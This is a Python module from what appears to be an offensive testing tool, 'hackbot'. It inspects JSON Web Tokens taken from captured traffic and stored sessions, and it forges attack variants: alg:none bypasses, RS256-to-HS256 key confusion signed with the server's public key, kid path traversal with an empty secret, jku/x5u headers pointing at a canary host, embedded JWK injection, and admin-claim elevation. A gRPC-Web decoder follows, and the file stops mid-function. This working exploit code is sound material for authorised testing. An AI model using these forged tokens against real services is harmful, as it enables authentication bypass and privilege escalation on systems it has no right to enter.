"""Offline JWT/JOSE inspection & tampering and schema-free Protobuf/gRPC-Web codec (0 RPS, implementation.md §3.3).

`hb jwt inspect|tamper` deterministically reads and crafts `alg:none`, RS256->HS256 confusion, `kid` injection,
`jku`/`x5u` SSRF, and claim-tamper variants (pure base64url + HMAC, no network). `hb proto decode|encode` uses
`blackboxprotobuf` to decode and re-encode raw Protobuf and gRPC-Web / gRPC-Web-Text frames without `.proto` files.
"""

from __future__ import annotations

import base64
import binascii
import datetime as dt
import gzip
import hashlib
import hmac
import io
import json
import re
import time
import zlib
from pathlib import Path
from typing import TYPE_CHECKING, Any, Callable, Iterable

from hackbot.core import fs_safe
from hackbot.core.paths import notes_path

if TYPE_CHECKING:  # pragma: no cover
    from hackbot.core.store import HuntStore


def _allowed_roots_from_run(
    store: "HuntStore | None",
    run: dict[str, Any] | None,
    allowed_roots: Iterable[Path | None] | None = None,
) -> tuple[Path, ...] | None:
    if allowed_roots is not None:
        return tuple(Path(r) for r in allowed_roots if r is not None)
    if store is None or run is None:
        return None
    tid = str(run["target_id"])
    role = str(run["role"])
    roots: list[Path] = [notes_path(store.config, tid, role, run_id=str(run["run_id"]))]
    t = store.get_target(tid)
    if t and t["shared_folder"]:
        roots.append(Path(str(t["shared_folder"])))
    return tuple(roots)

_KID_INJECTION = "../../../../dev/null"
_MAX_JWKS_PARSE_BYTES = 2 * 1024 * 1024
_JWT_TOKEN_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{4,}\.eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*")
_PEM_PUBKEY_RE = re.compile(
    r"-----BEGIN (?:RSA )?PUBLIC KEY-----[\s\S]{32,4096}?-----END (?:RSA )?PUBLIC KEY-----\r?\n?"
)


def _b64u_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64u_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _encode_segment(obj: Any) -> str:
    return _b64u_encode(json.dumps(obj, separators=(",", ":"), ensure_ascii=True).encode("utf-8"))


def _sign_hmac(signing_input: str, secret: bytes, hash_mod: Any) -> str:
    return _b64u_encode(hmac.new(secret, signing_input.encode("ascii"), hash_mod).digest())


def _sign_hs256(signing_input: str, secret: bytes) -> str:
    return _sign_hmac(signing_input, secret, hashlib.sha256)


def _int_to_b64u(val: int) -> str:
    byte_len = max(1, (val.bit_length() + 7) // 8)
    return _b64u_encode(val.to_bytes(byte_len, "big"))


def _generate_ephemeral_rsa_signer(kid: str = "hb-ephemeral-1") -> tuple[Any, dict[str, Any]]:
    """Generate an ephemeral RSA-2048 private key and its matching public JWK dict."""
    from cryptography.hazmat.primitives.asymmetric import rsa

    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub_nums = priv.public_key().public_numbers()
    pub_jwk: dict[str, Any] = {
        "kty": "RSA",
        "use": "sig",
        "alg": "RS256",
        "kid": kid,
        "n": _int_to_b64u(pub_nums.n),
        "e": _int_to_b64u(pub_nums.e),
    }
    return priv, pub_jwk


def _sign_rs256(priv_key: Any, header: dict[str, Any], claims: dict[str, Any]) -> str:
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import padding

    signing_input = f"{_encode_segment(header)}.{_encode_segment(claims)}"
    sig = priv_key.sign(signing_input.encode("ascii"), padding.PKCS1v15(), hashes.SHA256())
    return f"{signing_input}.{_b64u_encode(sig)}"


def _is_valid_jwt(cand: str) -> bool:
    s = (cand or "").strip()
    if s.count(".") != 2:
        return False
    try:
        _split(s)
        return True
    except (ValueError, binascii.Error, json.JSONDecodeError):
        return False


def _row_get(row: Any, key: str) -> Any:
    if row is None:
        return None
    if isinstance(row, dict):
        return row.get(key)
    try:
        return row[key] if key in row.keys() else None
    except Exception:
        return None


def _split(token: str) -> tuple[dict[str, Any], dict[str, Any], str]:
    parts = token.strip().split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT: expected header.payload[.signature]")
    header = json.loads(_b64u_decode(parts[0]))
    payload = json.loads(_b64u_decode(parts[1]))
    sig = parts[2] if len(parts) >= 3 else ""
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("JWT header/payload are not JSON objects")
    return header, payload, sig


def jwt_inspect(token: str) -> dict[str, Any]:
    try:
        header, payload, sig = _split(token)
    except (ValueError, binascii.Error, json.JSONDecodeError) as exc:
        return {"ok": False, "error": f"cannot parse JWT: {exc}"}
    alg = str(header.get("alg", "")).strip()
    flags: list[str] = []
    if alg.lower() == "none":
        flags.append("ALG_NONE")
    if alg.upper().startswith("HS"):
        flags.append("SYMMETRIC_HS")
    if alg.upper().startswith(("RS", "ES", "PS")):
        flags.append("ASYMMETRIC_CONFUSABLE")
    if "kid" in header:
        flags.append("HAS_KID")
    if "jku" in header:
        flags.append("HAS_JKU")
    if "x5u" in header:
        flags.append("HAS_X5U")
    if not sig:
        flags.append("UNSIGNED")
    return {
        "ok": True,
        "header": header,
        "claims": payload,
        "alg": alg,
        "kid": header.get("kid"),
        "has_signature": bool(sig),
        "flags": flags,
        "attack_surface": _attack_surface(flags),
    }


def _attack_surface(flags: list[str]) -> list[str]:
    hints: list[str] = [
        "test alg:none signature bypass + privilege claim elevation -> hb jwt tamper --mode alg_none --claims-json '{\"role\":\"admin\"}'"
    ]
    if "ASYMMETRIC_CONFUSABLE" in flags:
        hints.append("RS256->HS256 key confusion if server verifies with public key as HMAC secret -> --mode hs256")
    if "HAS_KID" in flags:
        hints.append("kid header may be used in a file/SQL lookup -> --mode kid")
    if "HAS_JKU" in flags or "HAS_X5U" in flags:
        hints.append("jku/x5u may fetch attacker JWKS (SSRF) -> --mode jku with an hb oob canary host")
    return hints


def extract_jwt_from_session(sess: Any) -> str | None:
    """Extract a raw JWT string from a SQLite `sessions` row (`jwt_raw`, `headers_json`, or `cookies_json`)."""
    if sess is None:
        return None
    raw = str(_row_get(sess, "jwt_raw") or "").strip()
    if raw and _is_valid_jwt(raw):
        return raw
    try:
        hdrs = json.loads(str(_row_get(sess, "headers_json") or "{}"))
    except ValueError:
        hdrs = {}
    if isinstance(hdrs, dict):
        for k, v in hdrs.items():
            if str(k).lower() == "authorization":
                val = str(v or "").strip()
                if val.lower().startswith("bearer "):
                    cand = val[7:].strip()
                    if _is_valid_jwt(cand):
                        return cand
    try:
        cookies = json.loads(str(_row_get(sess, "cookies_json") or "{}"))
    except ValueError:
        cookies = {}
    if isinstance(cookies, dict):
        for _ck, cv in cookies.items():
            val = str(cv or "").strip().strip('"').strip("'")
            if val.lower().startswith("bearer "):
                val = val[7:].strip()
            if _is_valid_jwt(val):
                return val
    return None


def describe_session_auth(sess: Any) -> dict[str, Any]:
    """Return safe, non-secret auth metadata for a `sessions` row (JWT header + claims + exp status, NEVER raw signature/secret)."""
    tok = extract_jwt_from_session(sess)
    if not tok:
        return {"auth_kind": "opaque"}
    info = jwt_inspect(tok)
    if not info.get("ok"):
        return {"auth_kind": "opaque"}
    claims = info.get("claims") if isinstance(info.get("claims"), dict) else {}
    flags = list(info.get("flags") or [])
    out: dict[str, Any] = {
        "auth_kind": "jwt",
        "alg": info.get("alg"),
        "kid": info.get("kid"),
        "claims": claims,
        "flags": flags,
    }
    raw_exp = claims.get("exp")
    exp_ts: float | None = None
    if isinstance(raw_exp, (int, float)) and not isinstance(raw_exp, bool):
        exp_ts = float(raw_exp)
    elif isinstance(raw_exp, str) and raw_exp.strip():
        try:
            exp_ts = float(raw_exp.strip())
        except ValueError:
            exp_ts = None
    if exp_ts is not None:
        expires_in_s = int(exp_ts - time.time())
        is_expired = expires_in_s <= 0
        if is_expired and "EXPIRED" not in flags:
            flags.append("EXPIRED")
        out["expired"] = is_expired
        out["expires_in_s"] = expires_in_s
        try:
            out["expires_at"] = (
                dt.datetime.fromtimestamp(exp_ts, tz=dt.timezone.utc)
                .isoformat()
                .replace("+00:00", "Z")
            )
        except (OverflowError, OSError, ValueError):
            pass
    return out


def jwt_tamper(
    token: str,
    *,
    mode: str = "all",
    claims: dict[str, Any] | None = None,
    pubkey_file: str | None = None,
    jku_url: str | None = None,
    allowed_roots: Iterable[Path | None] | None = None,
) -> dict[str, Any]:
    try:
        header, payload, _sig = _split(token)
    except (ValueError, binascii.Error, json.JSONDecodeError) as exc:
        return {"ok": False, "error": f"cannot parse JWT: {exc}"}

    resolved_pubkey: Path | None = None
    if pubkey_file:
        if allowed_roots is not None:
            try:
                resolved_pubkey = fs_safe.resolve_confined_path(pubkey_file, allowed_roots, require_file=True)
            except (ValueError, OSError) as exc:
                return {"ok": False, "error": f"pubkey_file rejected: {exc}"}
        else:
            resolved_pubkey = Path(pubkey_file)

    variants: dict[str, dict[str, Any]] = {}
    warnings: list[str] = []

    def _want(name: str) -> bool:
        return mode == "all" or mode == name

    tampered_claims = dict(payload)
    if claims:
        tampered_claims.update(claims)

    if _want("alg_none"):
        hdr = {**header, "alg": "none"}
        variants["alg_none"] = {"token": f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}.", "note": "alg:none, empty signature"}
        hdr_upper = {**header, "alg": "None"}
        variants["alg_None"] = {
            "token": f"{_encode_segment(hdr_upper)}.{_encode_segment(tampered_claims)}.",
            "note": "alg:None (case-sensitive bypass), empty signature",
        }

    if _want("hs256"):
        if resolved_pubkey is not None:
            try:
                raw_bytes = resolved_pubkey.read_bytes()
                secret = raw_bytes
                raw_text = raw_bytes.decode("utf-8", errors="replace")
                if raw_text.lstrip().startswith("{") and '"keys"' in raw_text:
                    extracted = _extract_public_keys_from_text(raw_text, str(resolved_pubkey))
                    orig_kid = str(header.get("kid") or "").strip()
                    chosen_pem = b""
                    if orig_kid:
                        for src_lbl, pem_b, _kobj in extracted:
                            if pem_b and src_lbl.endswith(f"#kid={orig_kid}"):
                                chosen_pem = pem_b
                                break
                    if not chosen_pem:
                        for _src_lbl, pem_b, _kobj in extracted:
                            if pem_b:
                                chosen_pem = pem_b
                                break
                    if chosen_pem:
                        secret = chosen_pem
                    else:
                        warnings.append("hs256 variant skipped: JWKS pubkey_file contained no convertible RSA/EC public keys")
                        secret = b""
                if secret:
                    hdr256 = {**header, "alg": "HS256"}
                    si256 = f"{_encode_segment(hdr256)}.{_encode_segment(tampered_claims)}"
                    variants["hs256"] = {
                        "token": f"{si256}.{_sign_hmac(si256, secret, hashlib.sha256)}",
                        "note": "RS256->HS256 confusion: HMAC-SHA256 signed with the server's public key PEM bytes",
                    }
                    stripped = secret.rstrip(b"\r\n")
                    if stripped and stripped != secret:
                        variants["hs256_stripped"] = {
                            "token": f"{si256}.{_sign_hmac(si256, stripped, hashlib.sha256)}",
                            "note": "RS256->HS256 confusion: HMAC-SHA256 signed with trailing-newline-stripped PEM bytes (matches servers using .strip())",
                        }
                    hdr384 = {**header, "alg": "HS384"}
                    si384 = f"{_encode_segment(hdr384)}.{_encode_segment(tampered_claims)}"
                    variants["hs384"] = {
                        "token": f"{si384}.{_sign_hmac(si384, secret, hashlib.sha384)}",
                        "note": "Asymmetric->HS384 confusion: HMAC-SHA384 signed with the server's public key PEM bytes",
                    }
                    hdr512 = {**header, "alg": "HS512"}
                    si512 = f"{_encode_segment(hdr512)}.{_encode_segment(tampered_claims)}"
                    variants["hs512"] = {
                        "token": f"{si512}.{_sign_hmac(si512, secret, hashlib.sha512)}",
                        "note": "Asymmetric->HS512 confusion: HMAC-SHA512 signed with the server's public key PEM bytes",
                    }
            except OSError as exc:
                warnings.append(f"hs256 variant skipped: cannot read pubkey_file: {exc}")
        else:
            warnings.append("hs256 variant needs --pubkey-file <server RSA public key PEM or JWKS JSON>")

    if _want("kid"):
        hdr = {**header, "kid": _KID_INJECTION, "alg": "HS256"}
        signing_input = f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}"
        variants["kid"] = {
            "token": f"{signing_input}.{_sign_hs256(signing_input, b'')}",
            "note": f"kid set to {_KID_INJECTION!r} (path traversal to an empty-key file); HS256 signed with empty secret",
        }

    ephemeral_rsa: tuple[Any, dict[str, Any]] | None = None

    def _get_ephemeral_rsa() -> tuple[Any, dict[str, Any]] | None:
        nonlocal ephemeral_rsa
        if ephemeral_rsa is None:
            try:
                kid_val = str(header.get("kid") or "hb-ephemeral-1")
                ephemeral_rsa = _generate_ephemeral_rsa_signer(kid=kid_val)
            except Exception as exc:
                warnings.append(f"ephemeral RSA key generation failed: {exc}")
                return None
        return ephemeral_rsa

    if _want("jku"):
        resolved_jku = (jku_url or "").strip()
        if resolved_jku:
            rsa_pair = _get_ephemeral_rsa()
            if rsa_pair is not None:
                priv_key, pub_jwk = rsa_pair
                hdr = {**header, "alg": "RS256", "kid": pub_jwk["kid"], "jku": resolved_jku}
                variants["jku"] = {
                    "token": _sign_rs256(priv_key, hdr, tampered_claims),
                    "jku_url": resolved_jku,
                    "jwks": {"keys": [pub_jwk]},
                    "note": f"RS256-signed with ephemeral key; jku points at {resolved_jku} (host returned jwks or poll hb oob)",
                }
        else:
            warnings.append("jku variant skipped: requires a registered OOB canary URL (run `hb oob new` first, or pass --jku-url)")

    if _want("x5u"):
        resolved_x5u = (jku_url or "").strip()
        if resolved_x5u:
            rsa_pair = _get_ephemeral_rsa()
            if rsa_pair is not None:
                priv_key, pub_jwk = rsa_pair
                hdr = {**header, "alg": "RS256", "kid": pub_jwk["kid"], "x5u": resolved_x5u}
                variants["x5u"] = {
                    "token": _sign_rs256(priv_key, hdr, tampered_claims),
                    "x5u_url": resolved_x5u,
                    "note": f"RS256-signed with ephemeral key; x5u points at {resolved_x5u} (poll hb oob after replay to prove SSRF/cert fetch)",
                }
        elif mode == "x5u":
            warnings.append("x5u variant skipped: requires a registered OOB canary URL (run `hb oob new` first, or pass --jku-url)")

    if _want("jwk"):
        rsa_pair = _get_ephemeral_rsa()
        if rsa_pair is not None:
            priv_key, pub_jwk = rsa_pair
            hdr = {**header, "alg": "RS256", "kid": pub_jwk["kid"], "jwk": pub_jwk}
            variants["jwk"] = {
                "token": _sign_rs256(priv_key, hdr, tampered_claims),
                "jwk": pub_jwk,
                "note": "Embedded attacker JWK header injection: RS256-signed with matching ephemeral RSA private key",
            }

    if _want("claim"):
        if claims:
            hdr = {**header, "alg": "none"}
            variants["claim"] = {"token": f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}.", "note": "claims merged, alg:none"}
        else:
            warnings.append("claim variant needs --claims-json (e.g. '{\"role\":\"admin\"}')")

    if not variants:
        return {"ok": False, "error": f"no tamper variants produced for mode {mode!r}", "warnings": warnings}
    return {"ok": True, "mode": mode, "variants": variants, "warnings": warnings}


def _collect_flow_jwts(raw: dict[str, Any]) -> list[tuple[str, list[str]]]:
    """Scan a raw flow dict for distinct JWTs and all locations where each token appears."""
    by_token: dict[str, list[str]] = {}

    def _add(tok: str, loc: str) -> None:
        t = tok.strip()
        if not t or t.count(".") < 2:
            return
        locs = by_token.setdefault(t, [])
        if loc not in locs:
            locs.append(loc)

    def _scan_headers(hdrs: Any, prefix: str) -> None:
        if not isinstance(hdrs, dict):
            return
        for k, v in hdrs.items():
            ks = str(k)
            sv = str(v or "")
            for m in _JWT_TOKEN_RE.finditer(sv):
                _add(m.group(0), f"{prefix}:{ks}")

    _scan_headers(raw.get("request_headers"), "request_header")
    _scan_headers(raw.get("response_headers") or raw.get("headers"), "response_header")

    for field_name, loc_name in (
        ("request_body", "request_body"),
        ("response_body", "response_body"),
        ("body", "response_body"),
    ):
        val = raw.get(field_name)
        if val is None:
            continue
        text = val if isinstance(val, str) else json.dumps(val, ensure_ascii=True)
        for m in _JWT_TOKEN_RE.finditer(text[:65_536]):
            _add(m.group(0), loc_name)

    return list(by_token.items())


def _extract_public_keys_from_text(text: str, source: str) -> list[tuple[str, bytes, Any]]:
    """Extract `(source, pem_bytes, crypto_key_or_none)` candidates from PEM or JWKS text."""
    found: list[tuple[str, bytes, Any]] = []
    seen_pems: set[bytes] = set()
    full_text = text or ""

    # Parse full JWKS JSON up to 2 MiB BEFORE slicing regex scans to 65,536 chars.
    stripped = full_text.strip()
    if (
        len(stripped) <= _MAX_JWKS_PARSE_BYTES
        and stripped.startswith("{")
        and '"keys"' in stripped
        and ('"kty"' in stripped or '"n"' in stripped)
    ):
        try:
            doc = json.loads(stripped)
        except ValueError:
            doc = None
        if isinstance(doc, dict) and isinstance(doc.get("keys"), list):
            try:
                import jwt as pyjwt
                from cryptography.hazmat.primitives import serialization
            except Exception:
                pyjwt = None
                serialization = None
            if pyjwt is not None:
                for jwk in doc["keys"][:64]:
                    if not isinstance(jwk, dict) or not jwk.get("kty"):
                        continue
                    try:
                        alg_cls = pyjwt.algorithms.get_default_algorithms()
                        kty = str(jwk.get("kty")).upper()
                        key_obj = None
                        if kty == "RSA" and "RS256" in alg_cls:
                            key_obj = alg_cls["RS256"].from_jwk(json.dumps(jwk))
                        elif kty == "EC" and "ES256" in alg_cls:
                            key_obj = alg_cls["ES256"].from_jwk(json.dumps(jwk))
                        if key_obj is not None:
                            pem_b = b""
                            if serialization is not None and hasattr(key_obj, "public_bytes"):
                                pem_b = key_obj.public_bytes(
                                    encoding=serialization.Encoding.PEM,
                                    format=serialization.PublicFormat.SubjectPublicKeyInfo,
                                )
                            kid = str(jwk.get("kid") or "")
                            src_lbl = f"{source}#kid={kid}" if kid else source
                            if pem_b:
                                seen_pems.add(pem_b)
                            found.append((src_lbl, pem_b, key_obj))
                    except Exception:
                        continue

    sample = full_text[:65_536]
    for m in _PEM_PUBKEY_RE.finditer(sample):
        pem_b = m.group(0).encode("utf-8", errors="ignore")
        if pem_b not in seen_pems:
            seen_pems.add(pem_b)
            found.append((source, pem_b, None))

    return found


def _verify_jwt_against_keys(token: str, header: dict[str, Any], keys: list[tuple[str, bytes, Any]]) -> dict[str, Any]:
    """Host-side boolean verification of a JWT without leaking secrets or signature bytes."""
    parts = token.strip().split(".")
    signing_input = f"{parts[0]}.{parts[1]}" if len(parts) >= 2 else ""
    sig = parts[2] if len(parts) >= 3 else ""
    alg = str(header.get("alg") or "").strip()
    alg_u = alg.upper()

    ver: dict[str, Any] = {
        "alg_is_none": alg.lower() == "none",
        "signature_empty": not bool(sig),
        "verified_hs256_empty_key": False,
        "verified_hs256_raw_pem": None,
        "verified_hs256_stripped_pem": None,
        "verified_asymmetric": None,
        "matched_pubkey_source": None,
    }
    if sig and alg_u == "HS256":
        ver["verified_hs256_empty_key"] = hmac.compare_digest(sig, _sign_hs256(signing_input, b""))

    if not keys or not sig:
        return ver

    if alg_u == "HS256":
        raw_match = False
        stripped_match = False
        for src, pem_b, _key_obj in keys:
            if not pem_b:
                continue
            if hmac.compare_digest(sig, _sign_hs256(signing_input, pem_b)):
                raw_match = True
                ver["matched_pubkey_source"] = ver["matched_pubkey_source"] or src
            stripped = pem_b.rstrip(b"\r\n")
            if stripped and hmac.compare_digest(sig, _sign_hs256(signing_input, stripped)):
                stripped_match = True
                ver["matched_pubkey_source"] = ver["matched_pubkey_source"] or src
        if any(pem_b for _, pem_b, _ in keys):
            ver["verified_hs256_raw_pem"] = raw_match
            ver["verified_hs256_stripped_pem"] = stripped_match
    elif alg_u.startswith(("RS", "ES", "PS")):
        try:
            import jwt as pyjwt
        except Exception:
            pyjwt = None
        if pyjwt is not None:
            asym_ok = False
            for src, pem_b, key_obj in keys:
                verify_key = key_obj if key_obj is not None else pem_b
                if not verify_key:
                    continue
                try:
                    pyjwt.decode(
                        token,
                        verify_key,
                        algorithms=[alg_u],
                        options={"verify_exp": False, "verify_aud": False, "verify_iss": False, "verify_nbf": False},
                    )
                    asym_ok = True
                    ver["matched_pubkey_source"] = ver["matched_pubkey_source"] or src
                    break
                except Exception:
                    continue
            ver["verified_asymmetric"] = asym_ok
    return ver


def resolve_target_pubkeys(
    store: "HuntStore",
    target_id: str,
    *,
    pubkey_flow_id: str | None = None,
    shared_folder: Path | None = None,
    flow_loader: Callable[[str, str | None], dict[str, Any] | None] | None = None,
) -> list[tuple[str, bytes, Any]]:
    """Gather candidate PEM/JWKS public keys from explicit pubkey_flow_id, target 2xx key endpoints, and shared files."""
    pubkeys: list[tuple[str, bytes, Any]] = []
    seen_fids: set[str] = set()

    def _load_pubkey_from_flow(pfid: str, flow_file_ref: str | None = None) -> None:
        if not pfid or pfid in seen_fids:
            return
        seen_fids.add(pfid)
        if flow_loader is not None:
            praw = flow_loader(pfid, flow_file_ref)
        else:
            ref = flow_file_ref
            if ref is None:
                pobs = store.get_observation(pfid)
                if not pobs or str(pobs["target_id"]) != target_id:
                    return
                ref = str(pobs["flow_file_ref"] or "")
            ppath = Path(str(ref or ""))
            if not ppath.is_file():
                return
            try:
                with gzip.open(ppath, "rt", encoding="utf-8", errors="replace") as gz:
                    praw = json.loads(gz.read())
            except (OSError, ValueError):
                return
        if isinstance(praw, dict):
            pb = praw.get("response_body") if "response_body" in praw else praw.get("body")
            ptext = pb if isinstance(pb, str) else (json.dumps(pb) if pb is not None else "")
            pubkeys.extend(_extract_public_keys_from_text(ptext, pfid))

    if pubkey_flow_id:
        pfid_clean = str(pubkey_flow_id).strip()
        pobs = store.get_observation(pfid_clean)
        if pobs and str(pobs["target_id"]) == target_id:
            _load_pubkey_from_flow(pfid_clean, str(pobs["flow_file_ref"] or ""))

    # Scan candidate key/jwks/pem 2xx flows on the same target (bounded for speed)
    key_rows = store.conn.execute(
        """
        SELECT flow_id, path_shape, body_len, flow_file_ref
        FROM observations
        WHERE target_id = ? AND status BETWEEN 200 AND 299 AND COALESCE(body_len, 0) BETWEEN 64 AND 2097152
        ORDER BY ts DESC
        LIMIT 120
        """,
        (target_id,),
    ).fetchall()
    for kr in key_rows:
        ps = str(kr["path_shape"] or "").lower()
        if any(tok in ps for tok in ("jwks", "keys", "pubkey", "public-key", "public_key", "cert", "pem", "openid")):
            _load_pubkey_from_flow(str(kr["flow_id"]), str(kr["flow_file_ref"] or ""))
            if len(pubkeys) >= 6:
                break
    # Fallback: if no explicit key endpoint matched, scan small recent 2xx flows for inline PEM/JWKS
    if not pubkeys:
        for kr in key_rows[:40]:
            _load_pubkey_from_flow(str(kr["flow_id"]), str(kr["flow_file_ref"] or ""))
            if len(pubkeys) >= 4:
                break

    if shared_folder is not None and shared_folder.is_dir() and not shared_folder.is_symlink():
        for pattern in ("*.pem", "*jwks*.json"):
            for cand_file in list(shared_folder.glob(pattern))[:4]:
                if cand_file.is_symlink():
                    continue
                try:
                    safe_cand = fs_safe.resolve_confined_path(cand_file, (shared_folder,), require_file=True)
                    pubkeys.extend(
                        _extract_public_keys_from_text(safe_cand.read_text(encoding="utf-8", errors="replace"), safe_cand.name)
                    )
                except (ValueError, OSError):
                    pass
    return pubkeys


def inspect_flow_jwts(
    store: "HuntStore",
    target_id: str,
    flow_id: str,
    *,
    pubkey_flow_id: str | None = None,
    shared_folder: Path | None = None,
    raw_flow: dict[str, Any] | None = None,
    obs_row: Any = None,
    pubkeys: list[tuple[str, bytes, Any]] | None = None,
) -> dict[str, Any]:
    """Sealed-token JWT oracle: inspect JWTs inside a host-stored flow and verify signatures without exposing raw tokens."""
    obs = obs_row if obs_row is not None else store.get_observation(flow_id)
    if not obs or str(obs["target_id"]) != target_id:
        return {"ok": False, "error": f"flow {flow_id!r} not found for this target"}
    if raw_flow is not None:
        raw: Any = raw_flow
    else:
        fpath = Path(str(obs["flow_file_ref"] or ""))
        if not fpath.is_file():
            return {"ok": False, "error": f"raw flow file missing for {flow_id!r}"}
        try:
            with gzip.open(fpath, "rt", encoding="utf-8", errors="replace") as gz:
                raw = json.loads(gz.read())
        except (OSError, ValueError) as exc:
            return {"ok": False, "error": f"cannot read flow {flow_id!r}: {exc}"}
    if not isinstance(raw, dict):
        return {"ok": False, "error": f"invalid flow payload for {flow_id!r}"}

    raw_tokens = _collect_flow_jwts(raw)
    if not raw_tokens:
        return {"ok": True, "flow_id": flow_id, "jwt_count": 0, "tokens": []}

    resolved_pubkeys = (
        pubkeys
        if pubkeys is not None
        else resolve_target_pubkeys(
            store,
            target_id,
            pubkey_flow_id=pubkey_flow_id,
            shared_folder=shared_folder,
        )
    )

    tokens_out: list[dict[str, Any]] = []
    for tok, locs in raw_tokens[:10]:
        info = jwt_inspect(tok)
        if not info.get("ok"):
            continue
        parts = tok.strip().split(".")
        sig_len = len(parts[2]) if len(parts) >= 3 else 0
        ver = _verify_jwt_against_keys(tok, info["header"], resolved_pubkeys)
        tokens_out.append(
            {
                "locations": locs,
                "alg": info["alg"],
                "kid": info["kid"],
                "header": info["header"],
                "claims": info["claims"],
                "has_signature": info["has_signature"],
                "signature_len": sig_len,
                "flags": info["flags"],
                "verification": ver,
            }
        )

    return {
        "ok": True,
        "flow_id": flow_id,
        "method": str(raw.get("method") or obs["method"]),
        "url": str(raw.get("url") or f"https://{obs['host']}{obs['path_shape']}"),
        "actor": str(raw.get("actor") or obs["actor_profile"]),
        "status": int(raw.get("status", obs["status"])),
        "jwt_count": len(tokens_out),
        "pubkey_sources_checked": sorted({src for src, _, _ in resolved_pubkeys})[:8],
        "tokens": tokens_out,
    }


def handle_jwt_op(
    payload: dict[str, Any],
    *,
    store: "HuntStore | None" = None,
    run: dict[str, Any] | None = None,
    allowed_roots: Iterable[Path | None] | None = None,
) -> dict[str, Any]:
    action = str(payload.get("action", "inspect"))
    # The JWT travels under "jwt": the reserved "token" key is the caller's capability token.
    token = str(payload.get("jwt") or "").strip()
    actor = str(payload.get("actor") or "").strip()
    if not token and actor and store is not None and run is not None:
        sess = store.get_session(str(run["target_id"]), actor)
        if sess is None:
            return {"ok": False, "error": f"no stored session for actor {actor!r}"}
        token = extract_jwt_from_session(sess) or ""
        if not token:
            jwt_actors = [
                str(r["actor_profile"])
                for r in store.list_sessions(str(run["target_id"]))
                if str(r["actor_profile"]) != actor and extract_jwt_from_session(r)
            ]
            if jwt_actors:
                hint = f"JWT-bearing stored actors on this target: {', '.join(jwt_actors[:6])} — rerun with `--actor <actor>` or pass a raw JWT"
            else:
                hint = "if a separate sub-role/API issues JWTs, pass the raw JWT directly or register that actor via `hb session set`"
            return {
                "ok": False,
                "error": f"session for actor {actor!r} carries cookie/opaque auth (no JWT stored on this actor); {hint}",
            }
    if not token:
        return {"ok": False, "error": "jwt requires a token (pass a raw JWT or --actor <actor>)"}
    if action == "inspect":
        return jwt_inspect(token)
    if action == "tamper":
        claims = payload.get("claims")
        if isinstance(claims, str):
            try:
                claims = json.loads(claims)
            except ValueError:
                return {"ok": False, "error": "claims must be valid JSON"}
        jku_url = str(payload.get("jku_url") or payload.get("canary_url") or "").strip() or None
        if not jku_url and store is not None and run is not None:
            probes = store.list_oob_probes(str(run["target_id"]))
            if probes:
                jku_url = f"https://{probes[0]['canary_host']}/jwks.json"
        return jwt_tamper(
            token,
            mode=str(payload.get("mode", "all")),
            claims=claims if isinstance(claims, dict) else None,
            pubkey_file=payload.get("pubkey_file"),
            jku_url=jku_url,
            allowed_roots=_allowed_roots_from_run(store, run, allowed_roots),
        )
    return {"ok": False, "error": f"unknown jwt action {action!r}; use inspect or tamper"}


_MAX_GZIP_DECOMPRESSED_BYTES = 4 * 1024 * 1024  # 4 MiB cap against gzip bombs
_B64_CHUNK_RE = re.compile(r"[A-Za-z0-9+/]+={0,2}")
_PROTO_CONTENT_TYPE_HINTS = (
    "application/grpc-web-text",
    "application/grpc-web",
    "application/grpc",
    "application/x-protobuf",
    "application/protobuf",
)


class _GzipSizeLimitError(ValueError):
    """Raised when a gzip-compressed gRPC-Web frame exceeds the decompressed byte cap."""


def _header_ci(headers: Any, name: str) -> str:
    if not isinstance(headers, dict):
        return ""
    target = name.lower()
    for k, v in headers.items():
        if str(k).lower() == target:
            return str(v or "")
    return ""


def _flow_body(flow: dict[str, Any], which: str) -> Any:
    """Lossless body for `request`/`response`: `<which>_body_b64` (binary/non-UTF-8 bytes) wins over the text field."""
    b64_val = flow.get(f"{which}_body_b64")
    if isinstance(b64_val, str) and b64_val:
        return base64.b64decode(b64_val, validate=True)
    return flow.get(f"{which}_body")


def _decode_grpc_web_text(text: str) -> bytes:
    cleaned = re.sub(r"\s+", "", text or "")
    if not cleaned:
        raise ValueError("empty grpc-web-text payload")
    chunks = _B64_CHUNK_RE.findall(cleaned)
    if not chunks or "".join(chunks) != cleaned:
        raise ValueError("invalid base64 characters in grpc-web-text payload")
    out = bytearray()
    for chunk in chunks:
        out.extend(base64.b64decode(chunk, validate=True))
    return bytes(out)


def _bounded_gzip_decompress(data: bytes, *, max_bytes: int | None = None) -> bytes:
    limit = _MAX_GZIP_DECOMPRESSED_BYTES if max_bytes is None else max_bytes
    out = bytearray()
    with gzip.GzipFile(fileobj=io.BytesIO(data), mode="rb") as gz:
        while True:
            remaining = limit - len(out) + 1
            chunk = gz.read(min(65536, remaining))
            if not chunk:
                break
            out.extend(chunk)
            if len(out) > limit:
                raise _GzipSizeLimitError(
                    f"gzip-compressed gRPC-Web frame exceeds max decompressed size ({limit} bytes)"
                )
    return bytes(out)


def _parse_grpc_web_trailers(raw: bytes) -> dict[str, str]:
    trailers: dict[str, str] = {}
    text = raw.decode("utf-8", errors="replace")
    for line in text.replace("\r\n", "\n").split("\n"):
        line = line.strip()
        if not line or ":" not in line:
            continue
        k, v = line.split(":", 1)
        trailers[k.strip().lower()] = v.strip()
    return trailers


def _parse_grpc_web_frames(
    raw: bytes,
    *,
    max_decompressed_bytes: int | None = None,
) -> tuple[list[bytes], dict[str, str], bool] | None:
    """Parse 5-byte gRPC-Web frames (1 flag byte + 4 big-endian length bytes).

    Returns ``(data_frames, trailers, any_compressed)`` if ``raw`` consists of one or more
    complete gRPC-Web frames, or ``None`` if framing headers/lengths do not match.
    """
    if len(raw) < 5:
        return None
    pos = 0
    data_frames: list[bytes] = []
